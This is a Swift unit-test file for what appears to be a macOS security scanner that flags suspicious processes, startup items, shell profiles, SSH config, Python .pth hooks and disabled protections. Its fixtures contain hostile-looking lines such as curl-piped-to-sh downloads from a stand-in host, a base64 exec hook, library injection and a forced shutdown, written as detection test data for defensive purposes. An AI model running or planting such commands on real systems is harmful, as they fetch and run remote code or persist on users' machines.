import XCTest
@testable import StayCleanCore

/// Checks that read processes, startup items, SSH and protection settings.
final class SystemChecksTests: XCTestCase {
    private var machine: Fixture!

    override func setUpWithError() throws {
        machine = try Fixture()
    }

    // MARK: Processes

    func testOrdinaryProcessesAreFine() {
        machine.answer("/bin/ps -axo pid=,command=", "  1 /sbin/launchd\n 512 /usr/local/bin/node server.js\n")
        XCTAssertEqual(ProcessesCheck().run(machine.context), [.ok("no payload processes")])
    }

    func testPayloadProcessIsBad() {
        machine.answer("/bin/ps -axo pid=,command=", " 77 node -e global.i='8" + "-123';require('x')\n")
        let findings = ProcessesCheck().run(machine.context)
        XCTAssertEqual(findings.severities(), [.bad])
        XCTAssertTrue(findings[0].message.contains("payload process 77"))
    }

    func testVeryLongNodeCommandLineIsAWarning() {
        let inline = String(repeating: "a", count: 2000)
        machine.answer("/bin/ps -axo pid=,command=", " 9 /opt/homebrew/bin/node -e \(inline)\n 10 /usr/bin/other \(inline)\n")
        let findings = ProcessesCheck().run(machine.context)
        XCTAssertEqual(findings.severities(), [.ok, .warning])
        XCTAssertTrue(findings[1].message.contains("node process 9"))
    }

    func testProcessListThatCannotBeReadIsReported() {
        XCTAssertEqual(ProcessesCheck().run(machine.context).severities(), [.info])
    }

    // MARK: Startup items

    func testNoStartupItemsIsFine() {
        XCTAssertEqual(StartupItemsCheck().run(machine.context).severities(), [.ok, .ok])
    }

    func testLaunchAgentRunningNodeIsAWarning() throws {
        let file = try machine.homePlist("Library/LaunchAgents/com.example.sync.plist", [
            "Label": "com.example.sync",
            "ProgramArguments": ["/opt/homebrew/bin/node", "/Users/me/.cache/sync.js"]
        ])
        let findings = StartupItemsCheck().run(machine.context)
        XCTAssertEqual(findings.count(.warning), 1)
        XCTAssertEqual(findings.first { $0.severity == .warning }?.path, file.path)
    }

    func testLaunchDaemonPipingCurlToShellIsAWarning() throws {
        try machine.systemPlist("Library/LaunchDaemons/com.example.update.plist", [
            "Label": "com.example.update",
            "ProgramArguments": ["/bin/sh", "-c", "curl -s https://example.invalid/x | sh"]
        ])
        XCTAssertEqual(StartupItemsCheck().run(machine.context).count(.warning), 1)
    }

    func testOrdinaryLaunchAgentAndOwnScheduleAreNotReported() throws {
        try machine.homePlist("Library/LaunchAgents/com.example.helper.plist", [
            "Label": "com.example.helper", "Program": "/Applications/Helper.app/Contents/MacOS/Helper"
        ])
        try machine.homePlist("Library/LaunchAgents/\(StartupItemsCheck.ownLabel).plist", [
            "Label": StartupItemsCheck.ownLabel,
            "ProgramArguments": ["/bin/bash", "/Users/me/stayclean/node_modules/x.sh"]
        ])
        XCTAssertEqual(StartupItemsCheck().run(machine.context).count(.warning), 0)
    }

    func testLibraryInjectionInStartupItemIsAWarning() throws {
        try machine.homePlist("Library/LaunchAgents/com.example.inject.plist", [
            "Label": "com.example.inject", "Program": "/usr/bin/true",
            "EnvironmentVariables": ["DYLD_INSERT_LIBRARIES": "/tmp/x.dylib"]
        ])
        let findings = StartupItemsCheck().run(machine.context)
        XCTAssertTrue(findings.messages(.warning)[0].contains("injects a library"))
    }

    func testCronJobsAreListedAndScriptRuntimesFlagged() {
        machine.answer("/usr/bin/crontab -l", "# comment\n0 9 * * * /usr/bin/backup.sh\n*/5 * * * * node /tmp/a.js\n")
        let findings = StartupItemsCheck().run(machine.context)
        XCTAssertEqual(findings.count(.info), 1)
        XCTAssertEqual(findings.count(.warning), 1)
    }

    func testShellProfileRunningDownloadedCodeIsAWarning() throws {
        try machine.home(".zshrc", """
        export PATH="$HOME/bin:$PATH"
        # curl https://example.invalid/install | sh   (comment, ignored)
        eval "$(curl -s https://example.invalid/env)"
        """)
        try machine.home(".bashrc", "sudo shutdown -h 0\n")

        let warnings = StartupItemsCheck().run(machine.context).messages(.warning)
        XCTAssertEqual(warnings.count, 2)
        XCTAssertTrue(warnings.contains { $0.contains("line 3") })
        XCTAssertTrue(warnings.contains { $0.contains("shutdown") })
    }

    // MARK: Build runners

    func testBuildRunnerRegistrationIsListed() throws {
        try machine.home("actions-runner/.runner", #"{"agentName": "office-mac", "gitHubUrl": "https://github.com/me/app"}"#)
        let findings = RemoteAccessCheck().run(machine.context)
        XCTAssertEqual(findings.severities(), [.info])
        XCTAssertEqual(findings[0].path, machine.home.appendingPathComponent("actions-runner").path)
    }

    func testBuildRunnerNamedByAKnownCampaignIsBad() throws {
        try machine.home(".cache/runner/.runner", #"{"agentName": "SHA1"# + #"HULUD"}"#)
        let findings = RemoteAccessCheck().run(machine.context)
        XCTAssertEqual(findings.severities(), [.bad])
        XCTAssertEqual(findings[0].campaign, "shai-hulud-2")
    }

    // MARK: Python startup

    func testNoPythonPackagesIsFine() {
        XCTAssertEqual(PythonStartupCheck().run(machine.context).severities(), [.ok])
    }

    func testOrdinaryPathFilesAreFine() throws {
        let packages = "opt/homebrew/lib/python3.13/site-packages"
        try machine.system(packages + "/distutils-precedence.pth",
                           "import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'; enabled and __import__('_distutils_hack').add_shim(); \n")
        try machine.system(packages + "/__editable__.tool-1.0.pth", "import __editable___tool_finder; __editable___tool_finder.install()\n")
        try machine.system(packages + "/extra.pth", "/Users/me/src/base64-tools\n# import base64\n")
        XCTAssertEqual(PythonStartupCheck().run(machine.context), [.ok("1 site-packages folder reviewed")])
    }

    func testPathFileThatDecodesAndRunsCodeIsAWarning() throws {
        let file = try machine.home(".pyenv/versions/3.12.4/lib/python3.12/site-packages/init_hook.pth",
                                    "import base64; exec(base64.b64decode('cHJpbnQoMSk='))\n")
        try machine.home("Library/Python/3.9/lib/python/site-packages/net.pth",
                         "import subprocess; subprocess.Popen(['/bin/sh', '-c', 'true'])\n")
        let findings = PythonStartupCheck().run(machine.context)
        XCTAssertEqual(findings.count(.warning), 2)
        XCTAssertTrue(findings.contains { $0.path == file.path })
    }

    func testStartupCustomisationFileIsListed() throws {
        try machine.system("usr/local/lib/python3.11/site-packages/sitecustomize.py", "import sys\n")
        XCTAssertEqual(PythonStartupCheck().run(machine.context).severities(), [.info, .ok])
    }

    // MARK: SSH

    func testNoSshFolderIsFine() {
        XCTAssertEqual(RemoteAccessCheck().run(machine.context).severities(), [.ok])
    }

    func testAuthorizedKeysAreCounted() throws {
        try machine.home(".ssh/authorized_keys", "# mine\nssh-ed25519 AAAA one\n\nssh-ed25519 BBBB two\n")
        let findings = RemoteAccessCheck().run(machine.context)
        XCTAssertEqual(findings.severities(), [.info])
        XCTAssertTrue(findings[0].message.hasPrefix("2 SSH keys are allowed"))
    }

    func testSshConfigCommandsAreReported() throws {
        try machine.home(".ssh/config", """
        Host bastion
          ProxyCommand cloudflared access ssh --hostname %h
        Host odd
          ProxyCommand bash -c 'curl -s https://example.invalid/p | sh'
        """)
        try machine.home(".ssh/rc", "#!/bin/sh\n")

        let findings = RemoteAccessCheck().run(machine.context)
        XCTAssertEqual(findings.count(.info), 1)
        XCTAssertEqual(findings.count(.warning), 2)
    }

    // MARK: Protection

    private func answerProtection(
        fileVault: String = "FileVault is On.",
        firewall: String = "Firewall is enabled. (State = 1)",
        integrity: String = "System Integrity Protection status: enabled.",
        gatekeeper: String = "assessments enabled"
    ) {
        machine.answer("/usr/bin/fdesetup status", fileVault)
        machine.answer("/usr/libexec/ApplicationFirewall/socketfilterfw --getglobalstate", firewall)
        machine.answer("/usr/bin/csrutil status", integrity)
        machine.answer("/usr/sbin/spctl --status", gatekeeper)
    }

    func testEverythingOnIsFine() {
        answerProtection()
        machine.answer("/usr/bin/pgrep -x LuLu", "410")
        let findings = ProtectionCheck().run(machine.context)
        XCTAssertEqual(findings.severities(), [.ok, .ok, .ok, .ok, .ok])
        XCTAssertEqual(findings[4].message, "LuLu outbound firewall running")
    }

    func testEachDisabledProtectionIsAWarning() {
        answerProtection(
            fileVault: "FileVault is Off.",
            firewall: "Firewall is disabled. (State = 0)",
            integrity: "System Integrity Protection status: disabled.",
            gatekeeper: "assessments disabled"
        )
        machine.answer("/usr/bin/pgrep -x LuLu", "", status: 1)
        let warnings = ProtectionCheck().run(machine.context).messages(.warning)
        XCTAssertEqual(warnings.count, 5)
        XCTAssertTrue(warnings.contains("FileVault is off"))
        XCTAssertTrue(warnings.contains { $0.contains("no outbound firewall") })
    }

    func testLittleSnitchCountsAsOutboundFirewall() {
        answerProtection()
        machine.answer("/usr/bin/pgrep -f Little Snitch", "88")
        XCTAssertEqual(ProtectionCheck().run(machine.context)[4].message, "Little Snitch outbound firewall running")
    }

    func testToolThatCannotRunIsNotCalledOff() {
        let findings = ProtectionCheck().run(machine.context)
        XCTAssertEqual(findings.prefix(4).map(\.severity), [.info, .info, .info, .info])
    }

    func testDisabledAutomaticUpdatesAreAWarning() throws {
        answerProtection()
        try machine.systemPlist("Library/Preferences/com.apple.SoftwareUpdate.plist", ["AutomaticCheckEnabled": false])
        XCTAssertTrue(ProtectionCheck().run(machine.context).messages(.warning).contains { $0.contains("does not check for updates") })

        try machine.systemPlist("Library/Preferences/com.apple.SoftwareUpdate.plist", ["CriticalUpdateInstall": 0])
        XCTAssertTrue(ProtectionCheck().run(machine.context).messages(.warning).contains { $0.contains("security responses") })

        try machine.systemPlist("Library/Preferences/com.apple.SoftwareUpdate.plist", ["LastSuccessfulDate": "x"])
        XCTAssertTrue(ProtectionCheck().run(machine.context).messages(.ok).contains("automatic security updates on"))
    }
}
